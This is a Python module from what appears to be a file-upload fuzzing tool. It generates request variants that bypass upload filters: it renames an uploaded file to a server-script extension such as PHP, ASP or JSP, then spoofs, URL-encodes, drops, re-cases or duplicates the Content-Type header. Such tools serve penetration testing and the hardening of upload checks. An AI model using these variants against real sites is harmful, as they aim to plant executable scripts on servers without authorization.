# -*- coding: utf-8 -*-
"""Content-Type 绕过策略"""

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import BACKEND_LANGUAGES


class ContentTypeStrategy(FuzzStrategy):
    name = "content_type"
    description = "Content-Type header bypass techniques"
    category = "content_type"

    MIME_TYPES = [
        'image/jpeg', 'image/png', 'image/gif', 'image/bmp',
        'image/webp', 'image/svg+xml', 'image/tiff',
        'text/plain', 'text/html',
        'application/octet-stream',
        'application/x-httpd-php',
        'application/x-php',
        'application/x-asp',
        'multipart/form-data',
        'image/php',
        'image/asp',
        'image/aspx',
        'image/jsp',
    ]

    def generate(self, template, filename, extension, content_type):
        if not content_type:
            return

        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            modified_template = self._replace_filename(template, filename_match,
                                                       "{}.{}".format(base_name, ext))

            for mime in self.MIME_TYPES:
                yield self._replace_content_type(modified_template, content_type, mime)

            url_encoded_types = [
                'image%2Fgif',
                'image%2Fjpeg',
                'image%2Fphp',
                'image%2F{}'.format(ext),
            ]
            for encoded_type in url_encoded_types:
                yield self._replace_content_type(modified_template, content_type, encoded_type)

            yield modified_template.replace('Content-Type: {}'.format(content_type), '')

            ct_variations = [
                ('Content-Type:', 'content-type:'),
                ('Content-Type:', 'CONTENT-TYPE:'),
                ('Content-Type: ', 'Content-Type:'),
                ('Content-Type: ', 'Content-Type:  '),
            ]

            for old, new in ct_variations:
                if old in modified_template:
                    yield modified_template.replace(old, new)

            if 'Content-Type:' in modified_template:
                double_ct = modified_template.replace(
                    'Content-Type: {}'.format(content_type),
                    'Content-Type: image/gif\r\nContent-Type: {}'.format(content_type)
                )
                yield double_ct

        executable_types = [
            'application/x-httpd-php',
            'application/x-php',
            'text/x-php',
            'application/x-asp',
            'application/x-aspx',
        ]
        for exec_type in executable_types:
            yield self._replace_content_type(template, content_type, exec_type)
